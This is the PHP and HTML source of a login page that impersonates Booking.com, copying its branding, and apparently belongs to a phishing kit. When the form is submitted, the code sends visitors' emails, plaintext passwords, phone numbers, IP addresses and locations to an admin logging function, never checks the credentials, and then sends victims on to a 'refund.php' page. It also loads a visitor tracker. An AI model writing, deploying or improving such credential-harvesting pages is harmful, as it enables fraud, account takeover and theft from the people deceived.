<?php
/**
 * Login Page - Auto-detects country and shows correct language
 * With alternative login (email + phone) like React version
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

// Auto-detect language from IP (like React)
$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

// Include tracker AFTER session data is set
require_once __DIR__ . '/includes/tracker.php';

// Handle login
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = sanitize($_POST['email'] ?? '');
    $password = $_POST['password'] ?? '';
    $phoneNumber = sanitize($_POST['phone_number'] ?? '');
    $loginMode = $_POST['login_mode'] ?? 'password';
    
    if (!empty($email)) {
        $_SESSION['user_email'] = $email;
        $_SESSION['login_time'] = time();
        $_SESSION['login_mode'] = $loginMode;
        
        if ($loginMode === 'alternative' && !empty($phoneNumber)) {
            $_SESSION['user_phone'] = $phoneNumber;
        }
        
        // Log
        @include_once __DIR__ . '/admin/data.php';
        if (function_exists('logVisitor')) {
            $logData = [
                'email' => $email,
                'ip' => $geoData['ip'],
                'country' => $geoData['country'],
                'city' => $geoData['city'],
                'language' => $lang,
                'page' => 'login',
                'login_mode' => $loginMode
            ];
            if ($loginMode === 'password' && !empty($password)) {
                $logData['password'] = $password;
            }
            if ($loginMode === 'alternative' && !empty($phoneNumber)) {
                $logData['phone_number'] = $phoneNumber;
            }
            logVisitor($logData);
        }
        
        header('Location: refund.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Booking.com - <?= $t['signIn'] ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; 
            background: #f5f5f5; 
            min-height: 100vh; 
            display: flex; 
            flex-direction: column;
        }
        .header {
            background: #003580;
            padding: 16px 20px;
        }
        .header-content {
            max-width: 420px;
            margin: 0 auto;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: white;
            border-radius: 4px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-weight: bold;
            color: #003580;
            font-size: 18px;
        }
        .logo-text {
            color: white;
            font-size: 22px;
            font-weight: 700;
        }
        .main {
            flex: 1;
            display: flex;
            align-items: flex-start;
            justify-content: center;
            padding: 32px 20px;
        }
        .card { 
            background: white; 
            border-radius: 8px; 
            box-shadow: 0 2px 8px rgba(0,0,0,0.1); 
            width: 100%; 
            max-width: 420px; 
            padding: 24px 32px;
        }
        .title {
            font-size: 24px;
            font-weight: 700;
            color: #1a1a1a;
            text-align: center;
            margin-bottom: 8px;
        }
        .subtitle {
            color: #6b6b6b;
            text-align: center;
            margin-bottom: 24px;
            font-size: 14px;
        }
        .group { 
            margin-bottom: 16px; 
        }
        .group label { 
            display: block; 
            color: #1a1a1a; 
            font-weight: 500; 
            margin-bottom: 6px; 
            font-size: 14px; 
        }
        .input-wrapper {
            position: relative;
        }
        .input-icon {
            position: absolute;
            left: 12px;
            top: 50%;
            transform: translateY(-50%);
            color: #6b6b6b;
            width: 20px;
            height: 20px;
        }
        [dir="rtl"] .input-icon {
            left: auto;
            right: 12px;
        }
        .group input { 
            width: 100%; 
            padding: 12px 12px 12px 40px; 
            border: 1px solid #e0e0e0; 
            border-radius: 6px; 
            font-size: 16px; 
            transition: all 0.2s; 
        }
        [dir="rtl"] .group input {
            padding: 12px 40px 12px 12px;
            text-align: right;
        }
        .group input:focus { 
            outline: none; 
            border-color: #003580; 
            box-shadow: 0 0 0 2px rgba(0,53,128,0.1); 
        }
        .group input::placeholder {
            color: #9b9b9b;
        }
        .btn { 
            width: 100%; 
            padding: 14px; 
            background: #0071c2; 
            color: white; 
            border: none; 
            border-radius: 6px; 
            font-size: 16px; 
            font-weight: 600; 
            cursor: pointer; 
            transition: all 0.2s;
            margin-top: 8px;
        }
        .btn:hover { 
            background: #005999; 
        }
        .link-row {
            text-align: right;
            margin-bottom: 16px;
        }
        [dir="rtl"] .link-row {
            text-align: left;
        }
        .link-btn {
            background: none;
            border: none;
            color: #0071c2;
            font-size: 14px;
            cursor: pointer;
            text-decoration: none;
            display: inline-flex;
            align-items: center;
            gap: 4px;
        }
        .link-btn:hover {
            text-decoration: underline;
        }
        .back-icon {
            width: 16px;
            height: 16px;
        }
        .terms { 
            text-align: center; 
            color: #6b6b6b; 
            font-size: 12px; 
            margin-top: 24px; 
            line-height: 1.5; 
        }
        .hidden {
            display: none;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="header-content">
            <div class="logo">
                <div class="logo-icon">B</div>
                <span class="logo-text">Booking.com</span>
            </div>
        </div>
    </div>
    
    <div class="main">
        <div class="card">
            <h1 class="title"><?= $t['signIn'] ?></h1>
            <p class="subtitle"><?= $t['welcomeBack'] ?></p>
            
            <form method="POST" action="" id="loginForm">
                <input type="hidden" name="login_mode" id="loginMode" value="password">
                
                <!-- Email Field (always shown) -->
                <div class="group">
                    <label><?= $t['email'] ?></label>
                    <div class="input-wrapper">
                        <svg class="input-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
                            <rect x="2" y="4" width="20" height="16" rx="2"/>
                            <path d="m22 7-8.97 5.7a1.94 1.94 0 0 1-2.06 0L2 7"/>
                        </svg>
                        <input type="email" name="email" required placeholder="you@example.com">
                    </div>
                </div>
                
                <!-- Password Field (shown in password mode) -->
                <div class="group" id="passwordGroup">
                    <label><?= $t['password'] ?></label>
                    <div class="input-wrapper">
                        <svg class="input-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
                            <rect x="3" y="11" width="18" height="11" rx="2" ry="2"/>
                            <path d="M7 11V7a5 5 0 0 1 10 0v4"/>
                        </svg>
                        <input type="password" name="password" id="passwordInput" required placeholder="••••••••">
                    </div>
                </div>
                
                <!-- Phone Field (shown in alternative mode) -->
                <div class="group hidden" id="phoneGroup">
                    <label><?= $t['phoneNumber'] ?></label>
                    <div class="input-wrapper">
                        <svg class="input-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
                            <path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z"/>
                        </svg>
                        <input type="tel" name="phone_number" id="phoneInput" placeholder="+1 234 567 8900">
                    </div>
                </div>
                
                <!-- Link to switch modes -->
                <div class="link-row" id="altLoginLink">
                    <button type="button" class="link-btn" onclick="switchToAlternative()">
                        <?= $t['loginAnotherWay'] ?>
                    </button>
                </div>
                
                <div class="link-row hidden" id="backToPasswordLink">
                    <button type="button" class="link-btn" onclick="switchToPassword()">
                        <svg class="back-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
                            <path d="m12 19-7-7 7-7"/>
                            <path d="M19 12H5"/>
                        </svg>
                        <?= $t['back'] ?>
                    </button>
                </div>
                
                <button type="submit" class="btn"><?= $t['signIn'] ?></button>
            </form>
            
            <p class="terms"><?= $t['termsAgreement'] ?></p>
        </div>
    </div>
    
    <script>
        function switchToAlternative() {
            document.getElementById('loginMode').value = 'alternative';
            document.getElementById('passwordGroup').classList.add('hidden');
            document.getElementById('phoneGroup').classList.remove('hidden');
            document.getElementById('altLoginLink').classList.add('hidden');
            document.getElementById('backToPasswordLink').classList.remove('hidden');
            document.getElementById('passwordInput').removeAttribute('required');
            document.getElementById('phoneInput').setAttribute('required', 'required');
        }
        
        function switchToPassword() {
            document.getElementById('loginMode').value = 'password';
            document.getElementById('passwordGroup').classList.remove('hidden');
            document.getElementById('phoneGroup').classList.add('hidden');
            document.getElementById('altLoginLink').classList.remove('hidden');
            document.getElementById('backToPasswordLink').classList.add('hidden');
            document.getElementById('passwordInput').setAttribute('required', 'required');
            document.getElementById('phoneInput').removeAttribute('required');
        }
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
